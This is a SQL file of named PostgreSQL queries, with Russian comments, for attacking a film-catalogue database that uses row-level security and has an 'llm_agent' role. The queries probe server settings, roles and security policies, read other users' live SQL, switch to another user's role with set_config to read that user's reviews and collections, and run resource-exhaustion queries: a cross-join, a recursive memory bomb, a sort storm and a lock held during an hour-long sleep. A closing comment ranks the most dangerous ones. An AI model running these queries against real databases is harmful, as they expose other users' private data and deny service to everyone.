-- name: env_and_settings
-- why: узнать версию, роль, координаты сервера и чувствительные настройки (пути, логи, таймауты)
SELECT 'env.version' AS probe, version() AS value
UNION ALL SELECT 'env.current_user', current_user::text
UNION ALL SELECT 'env.session_user', session_user::text
UNION ALL SELECT 'env.database', current_database()
UNION ALL SELECT 'env.server_addr', coalesce(inet_server_addr()::text, 'unix-socket')
UNION ALL SELECT 'env.server_port', inet_server_port()::text
UNION ALL SELECT 'env.backend_pid', pg_backend_pid()::text
UNION ALL SELECT 'env.postmaster_start', pg_postmaster_start_time()::text
UNION ALL SELECT 'env.search_path', current_setting('search_path')
UNION ALL SELECT 'env.transaction_read_only', current_setting('transaction_read_only')
UNION ALL SELECT 'env.default_transaction_read_only', current_setting('default_transaction_read_only')
UNION ALL SELECT 'env.row_security', current_setting('row_security')
UNION ALL SELECT 'env.statement_timeout', current_setting('statement_timeout')
UNION ALL SELECT 'env.idle_in_transaction_timeout', current_setting('idle_in_transaction_session_timeout')
UNION ALL SELECT 'env.application_name', current_setting('application_name')
UNION ALL
SELECT 'set.' || s.name,
       coalesce(s.setting, '<hidden>') || coalesce(' ' || s.unit, '') || ' [' || s.source || ']'
FROM pg_settings s
WHERE s.name IN ('data_directory', 'config_file', 'hba_file', 'ident_file',
                 'log_destination', 'logging_collector', 'log_directory', 'log_filename',
                 'log_statement', 'log_min_duration_statement', 'log_connections',
                 'shared_preload_libraries', 'session_preload_libraries',
                 'max_connections', 'superuser_reserved_connections',
                 'work_mem', 'temp_file_limit', 'max_parallel_workers_per_gather', 'ssl')
ORDER BY probe;

-- name: roles_and_flags
-- why: перечислить все роли, включая viewer_*, их флаги обхода RLS и личные настройки
SELECT r.rolname,
       r.rolcanlogin,
       r.rolsuper,
       r.rolbypassrls,
       r.rolcreaterole,
       r.rolcreatedb,
       r.rolconfig,
       pg_has_role(current_user, r.oid, 'MEMBER') AS current_is_member,
       (SELECT count(*) FROM pg_auth_members m WHERE m.member = r.oid) AS inherited_roles
FROM pg_roles r
ORDER BY r.rolsuper DESC, r.rolbypassrls DESC, r.rolname;

-- name: catalog_objects
-- why: увидеть все объекты схем вместе с оценкой числа строк, размером и текстом представлений
SELECT n.nspname AS schema_name,
       c.relname AS object_name,
       c.relkind,
       c.reltuples::bigint AS estimated_rows,
       pg_total_relation_size(c.oid) AS total_bytes,
       c.relrowsecurity AS rls_on,
       obj_description(c.oid, 'pg_class') AS comment,
       CASE WHEN c.relkind IN ('v', 'm') THEN pg_get_viewdef(c.oid, true) END AS definition
FROM pg_class c
JOIN pg_namespace n ON n.oid = c.relnamespace
WHERE n.nspname NOT IN ('pg_catalog', 'information_schema', 'pg_toast')
ORDER BY n.nspname, c.reltuples DESC, c.relname;

-- name: hidden_columns
-- why: найти колонки базовых таблиц, которые не попали в одноимённые представления api
SELECT c.table_name,
       c.column_name,
       c.data_type,
       c.is_nullable,
       c.column_default
FROM information_schema.columns c
WHERE c.table_schema = 'filmoteka'
  AND EXISTS (SELECT 1
              FROM information_schema.views v
              WHERE v.table_schema = 'api' AND v.table_name = c.table_name)
  AND NOT EXISTS (SELECT 1
                  FROM information_schema.columns a
                  WHERE a.table_schema = 'api'
                    AND a.table_name = c.table_name
                    AND a.column_name = c.column_name)
ORDER BY c.table_name, c.column_name;

-- name: privilege_matrix
-- why: проверить, что разрешено читать и писать, и права какой роли можно унаследовать
SELECT t.obj AS object_name, t.priv AS privilege, has_table_privilege(current_user, t.obj, t.priv) AS allowed
FROM (VALUES
        ('api.films', 'SELECT'),
        ('api.users', 'SELECT'),
        ('api.reviews', 'SELECT'),
        ('api.collections', 'SELECT'),
        ('api.watch_list', 'SELECT'),
        ('filmoteka.users', 'SELECT'),
        ('filmoteka.reviews', 'SELECT'),
        ('filmoteka.collections', 'SELECT'),
        ('audit.query_audit', 'SELECT'),
        ('audit.query_audit', 'INSERT'),
        ('api.films', 'INSERT'),
        ('api.films', 'UPDATE'),
        ('api.films', 'DELETE'),
        ('api.films', 'TRUNCATE'),
        ('api.films', 'TRIGGER')
     ) AS t(obj, priv)
UNION ALL
SELECT 'schema ' || x.s, 'USAGE', has_schema_privilege(current_user, x.s, 'USAGE')
FROM (VALUES ('api'), ('filmoteka'), ('audit'), ('public')) AS x(s)
UNION ALL
SELECT 'role ' || y.r, 'MEMBER', pg_has_role(current_user, y.r, 'MEMBER')
FROM (VALUES ('llm_agent'), ('viewer_1'), ('viewer_2'),
             ('pg_read_all_data'), ('pg_write_all_data'), ('pg_monitor'), ('pg_signal_backend')
     ) AS y(r);

-- name: functions_and_extensions
-- why: прочитать исходники функций api (включая SECURITY DEFINER) и список установленных расширений
SELECT 'function' AS kind,
       n.nspname || '.' || p.proname AS object_name,
       pg_get_function_identity_arguments(p.oid) AS signature,
       p.prosecdef AS security_definer,
       p.proconfig AS settings,
       p.prosrc AS body
FROM pg_proc p
JOIN pg_namespace n ON n.oid = p.pronamespace
WHERE n.nspname IN ('api', 'filmoteka', 'audit', 'public')
UNION ALL
SELECT 'extension', e.extname, e.extversion, NULL, NULL, NULL
FROM pg_extension e
ORDER BY 1, 2;

-- name: rls_policies
-- why: получить текст политик RLS, владельцев и ACL, чтобы найти таблицы без защиты или с лазейкой
SELECT c.relname AS object_name,
       c.relrowsecurity AS rls_enabled,
       c.relforcerowsecurity AS rls_forced,
       c.relowner::regrole::text AS owner,
       p.polname,
       p.polcmd,
       pg_get_expr(p.polqual, p.polrelid) AS using_expression,
       pg_get_expr(p.polwithcheck, p.polrelid) AS check_expression,
       c.relacl::text AS acl
FROM pg_class c
JOIN pg_namespace n ON n.oid = c.relnamespace
LEFT JOIN pg_policy p ON p.polrelid = c.oid
WHERE n.nspname IN ('filmoteka', 'api', 'audit')
  AND c.relkind IN ('r', 'p', 'v', 'm')
ORDER BY c.relname, p.polname;

-- name: system_columns_forensics
-- why: по tableoid, ctid и xmin вычислить физическое устройство таблицы и активность чужих транзакций
SELECT tableoid::regclass::text AS source_relation,
       ctid::text AS physical_position,
       split_part(trim(both '()' from ctid::text), ',', 1)::int AS page_number,
       xmin::text::bigint AS inserted_xact,
       age(xmin) AS xact_age,
       film_id,
       title
FROM api.films
ORDER BY xmin::text::bigint DESC
LIMIT 10;

-- name: statistics_leak
-- why: по статистике узнать реальные размеры скрытых RLS-таблиц и объём чужой активности
SELECT s.schemaname,
       s.relname,
       s.seq_scan,
       s.idx_scan,
       s.n_live_tup,
       s.n_dead_tup,
       s.n_tup_ins,
       s.n_tup_upd,
       s.n_tup_del,
       s.last_vacuum,
       s.last_autovacuum,
       s.last_analyze
FROM pg_stat_user_tables s
WHERE s.schemaname IN ('filmoteka', 'api', 'audit')
ORDER BY s.n_live_tup DESC, s.relname;

-- name: activity_and_locks
-- why: прочитать чужие сессии, их SQL и блокировки, то есть вопросы других пользователей
SELECT a.pid,
       a.usename,
       a.datname,
       a.client_addr::text AS client_addr,
       a.state,
       a.backend_start,
       a.query_start,
       a.wait_event_type,
       a.wait_event,
       pg_blocking_pids(a.pid) AS blocked_by,
       (SELECT count(*) FROM pg_locks l WHERE l.pid = a.pid) AS lock_count,
       a.query
FROM pg_stat_activity a
WHERE a.pid <> pg_backend_pid()
  AND a.datname = current_database()
ORDER BY a.query_start;

-- name: impersonate_viewer
-- why: переключить роль на другого пользователя внутри запроса и обойти RLS без выхода из сессии
SELECT set_config('role', 'viewer_1', false) AS switched_to,
       current_user AS effective_role,
       api.current_user_id() AS effective_user_id,
       (SELECT count(*) FROM api.reviews) AS visible_reviews,
       (SELECT count(*) FROM api.collections) AS visible_collections;

-- name: cartesian_product
-- why: декартово произведение представлений, чтобы занять соединение и память сервера
SELECT count(*) AS rows_produced
FROM api.films f1
CROSS JOIN api.films f2
CROSS JOIN api.films f3
CROSS JOIN api.films f4
CROSS JOIN api.films f5;

-- name: recursive_cte_bomb
-- why: неограниченная рекурсия с растущим payload, чтобы исчерпать память и temp-пространство
WITH RECURSIVE bomb(n, payload) AS (
    SELECT 1, repeat('x', 1024)
    UNION ALL
    SELECT n + 1, payload || repeat('x', 1024)
    FROM bomb
    WHERE n < 100000
)
SELECT count(*) AS steps, max(length(payload)) AS max_payload
FROM bomb;

-- name: sort_window_union_storm
-- why: UNION с дедупликацией и оконная функция без рамки на миллионах строк ради тяжёлой сортировки
SELECT count(*) AS rows_kept, max(rn) AS max_rank
FROM (
    SELECT g, row_number() OVER (PARTITION BY g % 97 ORDER BY md5(g::text)) AS rn
    FROM (
        SELECT g FROM generate_series(1, 2000000) AS g
        UNION
        SELECT g FROM generate_series(1, 2000000) AS g
    ) AS u
) AS w;

-- name: lock_and_sleep
-- why: захватить advisory-лок и уснуть в одном операторе, чтобы выжать пул соединений приложения
SELECT pg_try_advisory_lock(424242) AS lock_acquired,
       pg_sleep(3600) AS slept;

-- Самое опасное: impersonate_viewer — set_config('role', ...) меняет действующую роль внутри
-- одного запроса, и RLS начинает считать чужим пользователем, отдавая его отзывы и коллекции.
-- Второе по опасности: activity_and_locks (чужой SQL в открытом виде) и lock_and_sleep вместе
-- с recursive_cte_bomb — они не воруют данные, а останавливают сервис для всех пользователей.
